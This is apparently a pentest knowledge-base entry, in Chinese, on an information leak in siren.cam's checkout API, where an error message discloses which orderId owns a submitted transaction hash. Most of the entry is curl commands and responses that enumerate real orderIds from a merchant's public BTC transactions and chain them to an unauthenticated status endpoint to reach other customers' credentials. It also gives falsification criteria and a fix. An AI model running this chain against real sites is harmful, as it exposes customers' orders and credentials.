# siren.cam POST /api/checkout/notify-sent：400 报错回显 txid 归属的 orderId（txid → orderId 反查 oracle）

> 与同站三条条目的边界，别合并：
> - **kb#893**：同端点的**写方向** —— 零鉴权跨订单覆盖 `claimedTxid`（IDOR 写）；
> - **本条**：**错误文案的信息泄露** —— 已被认领的 txid 会回显占用它的 orderId；
> - **kb#877**：`GET /api/feed` 泄露真实 orderId + `GET /api/checkout/status` 零鉴权读他人订单凭据（本条的下游消费端）。
>
> 经验提醒：本条实测时该端点**已加固**（64-hex 格式校验 + 合成 hash 黑名单 + 全站 txid 去重），
> 与 kb#893 记录的「任意 txHash 一律 200 success 并原样入库」相反，复核时以当前行为为准。

## 一、前置条件
- 零账号、零 Cookie、零 Authorization、零 Referer；目标公网可达。
- `curl -sS -k --http1.1 --noproxy '*'`：站点仅接受 HTTP/1.1，且存在间歇性 TLS 断连（`HTTP=000`，约 10s），重试即可。
- 需先掌握**商户收款地址**，再从公链浏览器取该地址**真实入账的 txid**：
  - TRON/TRC20：`POST /api/checkout` 回显的收款地址；
  - BTC：`POST /api/checkout` 加 `"coin":"BTC"`，回显 `wallet.address`（本次实测 `bc1q9l3frfszwnetxm9dxu3vps2ywfmxukhq5xx2ht`）。
- 请求节奏：间隔 ≥4s；遇 429 / nginx 限流等 62s 后续跑。

## 二、复现 A：TRON/TRC20 最小四步

### 0) 零凭据建单，拿一个自己的 orderId 作提交载体（这步本身不是漏洞点）
```bash
H=https://<host>
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout" \
  -H 'Content-Type: application/json' \
  --data-binary '{"tierId":"tier-10","productName":"t","quantity":1,"totalAmount":4.99,"paymentMethod":"crypto","coin":"TRON"}'
# → 200 {"success":true,"orderId":"ord_r9vrjpf","referenceCode":"SI-...","customerId":"cust_...",
#        "recoveryPhrase":"...","lockedCoinAmount":"4.99 USDT (TRC-20)"}
```

### 1) 核心：把「别人的」真实 txid 提交到自己的订单
```bash
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/notify-sent" \
  -H 'Content-Type: application/json' \
  --data-binary '{"orderId":"ord_r9vrjpf","txHash":"3ae5b7d5d426397ef31da87cb4fbf664e4b1ae3c3672de33b48ce5ba09e9070c"}'
```
实测回显：
```
HTTP/1.1 400 Bad Request
{"success":false,"error":"This transaction hash has already been claimed for order #ord_69cnbpm.
 Reused hashes are strictly rejected."}
```
⇒ 服务端把「该 txid 由哪个 orderId 占用」明文回给匿名请求者，而 `ord_69cnbpm` 与本请求者毫无关系。

### 2) 阴性对照 A：合成 / 畸形 hash 走另外的独立分支
```bash
# 64 个 0（或 64 个 f）
{"orderId":"...","txHash":"0000...0000"}
# → 400 {"success":false,"error":"Rejected dummy / synthetic transaction hash."}

# 空串 / 非 64 hex
{"orderId":"...","txHash":"abc"}
# → 400 {"success":false,"error":"Invalid transaction hash format. Must be a 64-character hexadecimal hash."}
```

### 3) 阴性对照 B：从未被认领的真实格式 txid → 200 且不含任何 orderId
```bash
{"orderId":"...","txHash":"4a5e1e4baab89f3a32518a88c31bc87f618f76673e2cc77ab2127b7afdeda33b"}
# → 200 {"success":true,"message":"Deposit claim recorded and verified on blockchain."}
```
⇒ 反证 400 文案里的 `order #ord_69cnbpm` 是**真实归属泄露**，不是固定模板。
另：`GET /api/checkout/notify-sent` → 405（方法正确，排除统一拦截层）。

## 三、复现 B：BTC 公开链全量入账 → 批量 orderId（2026-11-09 扩充验证）

把「单点 oracle」升级成「订单清单批量产出」的完整链路，全程只用公开链上数据 + 匿名站内请求。

### 0) 零凭据建单，顺便拿到商户 BTC 收款地址
```bash
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout" \
  -H 'Content-Type: application/json' \
  --data-binary '{"tierId":"tier-10","productName":"probe","quantity":1,"paymentMethod":"crypto","coin":"BTC"}'
# → 200 {"success":true,"orderId":"ord_sn1savv","referenceCode":"SI-...","customerId":"cust_...",
#        "wallet":{"coin":"BTC","address":"bc1q9l3frfszwnetxm9dxu3vps2ywfmxukhq5xx2ht"},"totalAmount":4.99}
```

### 1) 公开链上取全量入账 txid（不需要任何站内权限）
```bash
curl -sS 'https://blockstream.info/api/address/bc1q9l3frfszwnetxm9dxu3vps2ywfmxukhq5xx2ht/txs'
# → 200，25 条交易，其中 23 条 outputs 指向该商户地址（另 2 条为无向该地址输出的混入交易）
#   例：73bd95ae23900006d9f27a676624bf11ea7861fb85458749766a4c597150e209
#       9e32750d3b7d544e28091cd690307af8715739c4d5dcd753f68aa02d1be9c949
```
落地建议：`btc_txs.json` 原始 JSON → `inbound_txids.txt`（只留 outputs 含目标地址的 hash）→ 逐条提交并把结果写 `txid_map.tsv`。

### 2) 逐条提交，读 400 文案里的归属订单号
```bash
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/notify-sent" \
  -H 'Content-Type: application/json' \
  --data-binary '{"orderId":"ord_sn1savv","txHash":"73bd95ae23900006d9f27a676624bf11ea7861fb85458749766a4c597150e209"}'
# → 400 {"success":false,"error":"This transaction hash has already been claimed for order #ord_wntipht.
#         Reused hashes are strictly rejected."}
```
23 条入账实测命中 6 条，得到 6 个真实 orderId（含上例）：

| txid（前 12 位） | 回显归属 |
|---|---|
| 73bd95ae2390…e209 | ord_wntipht |
| 9e32750d3b7d…c949 | ord_61un8dd |
| 9b2097561d1b…15d2 | ord_nymnzn5 |
| 3ae5b7d5d426…070c | ord_69cnbpm |
| 2e7c08c9063b…0aa7 | ord_z6o3zfm |
| cb77ef396e91…71b3 | ord_x319k0z |

其余 17 条走**另一个独立分支**（不是统一拦截）：
```
400 {"success":false,"error":"Transaction hash is an old/replayed transaction that occurred before this order was created."}
```

### 3) 复核：反查出的 orderId 真实存在，且 claimedTxid 逐字对上
```bash
curl -sS -k "$H/api/checkout/status?orderId=ord_wntipht"
# → 200 {"success":true,"orderId":"ord_wntipht","referenceCode":"SI-AHZXJ9","status":"awaiting_deposit",
#         "isPaid":false,"claimedTxid":"73bd95ae23900006d9f27a676624bf11ea7861fb85458749766a4c597150e209",
#         "customerId":"cust_...","credentials":null}
```
6 个 orderId 全部 200，`claimedTxid` 与所提交 txid 逐字一致 ⇒ 上一步回显不是伪造，链路闭合。
本次 6 单均 `isPaid:false`（未付款）故 `credentials:null`；该 status 接口无鉴权无归属校验，
**这些订单一旦被真实付清，同一条链即可直读其凭据 / 可兑现 token** —— oracle 给的是"未来已付单"的预知入口。

### 4) 第 4 类对照：真实但与商户地址无关的 txid
```bash
# 最新区块里与本站无关的一条交易
{"orderId":"ord_sn1savv","txHash":"25a6aa6d7ebf28af66739f1e634e730ad60724d0fae2337a084c90b03911f326"}
# → 400 {"success":false,"error":"Transaction outputs do not contain a payment to the store deposit address."}
```
⇒ 五个分支（格式非法 / 合成 hash / 无付款输出 / 旧交易 / 已认领）文案各不相同，已认领分支才吐 orderId。

## 四、判据（三条全中才成立）
1. 提交**已被他人认领**的真实 txid → 400，且 error 文案**带出具体 orderId**；
2. 合成 hash / 畸形格式 / 无付款输出 / 旧交易 / 未被认领 txid 各分支**均不回显** orderId（差分可辨，不是统一 400）；
3. 回显的 orderId 不属于本会话（本会话未创建它，也无任何凭据可访问其 customer），且 `/api/checkout/status` 回读的 `claimedTxid` 与所提 txid 一致。

## 五、影响与验证链路
- 泄露两条事实：`某 txid 是否已被认领` + `由哪个 orderId 认领`。
- 遍历商户公开收款地址（BTC / TRON / ETH 地址池）的全部入账 txid，即可把**链上资金流与站内真实 orderId 一一映射**，得到一张真实成交订单清单（实测 23 条入账 → 6 个 orderId，命中率约 26%）。
- 可与同站已确认缺陷串联：
  ```
  公开链上 txid ──(本条)──▶ 真实 orderId ──(kb#877 零鉴权 /api/checkout/status)──▶ 订单凭据 / verificationToken
  ```
  即绕开「orderId 为 ~36-bit 随机不可枚举」这唯一屏障，形成仅依赖公开数据的 orderId 发现新通道；与 `/api/feed` 那条相比，本通道的数据源是商户地址全量历史（可达数千条），而非固定 10 条静态种子。
- 定 **medium**：单次只泄露一条归属且需先掌握真实 txid；但可对全量入账批量化，且直接衔接零鉴权订单读取，是本目标获卡链上"从公开数据到他人凭据"的关键一环。

## 六、证伪条件
- 对已被认领的 txid 返回**不含 orderId 的泛化错误**（如统一 "该交易号无效或已被使用"）；
- 或返回 200 且不提示归属；
- 或所有分支（含未被认领）都回显同一 orderId 模板。
以上任一成立则本条不成立。

## 七、失败时的常见原因
- **恒 200 `{"success":true}`**：该部署尚未加去重（回到 kb#893 时代的行为）——此时改走写方向 IDOR 验证，本条不成立。
- **恒 400 且文案固定**：说明已改成泛化错误（已修复）。
- **400 "Invalid transaction hash format"**：txid 不是 64 位十六进制（TRON 的 txid 也是 64 hex；BTC 不要带 `0x` 前缀）。
- **400 "Rejected dummy / synthetic"**：txid 落在合成 hash 黑名单（全 0、全 f、连续序号等），换一条真实链上 txid。
- **400 "Transaction outputs do not contain a payment to the store deposit address"**：该 txid 没给本商户地址打钱，或你换到别的收款地址上了。
- **400 "old/replayed transaction ... before this order was created"**：该 txid 的入账时间早于你所提交的 orderId 创建时间——用一个**新建的**探针单去提交历史 txid。
- **`HTTP=000`**：TLS 被掐断，加 `--http1.1` 并重试，不要用 HTTP/2 强行握手。
- **429 / Too many order requests / nginx 限流**：请求间隔提到 ≥4s，命中后等 62s。

## 八、修复建议
统一返回泛化文案（如「交易号无效或已被使用」），不在任何错误分支回显订单归属；同时该端点应校验会话与订单归属，且 txid 去重校验不应暴露占用方标识。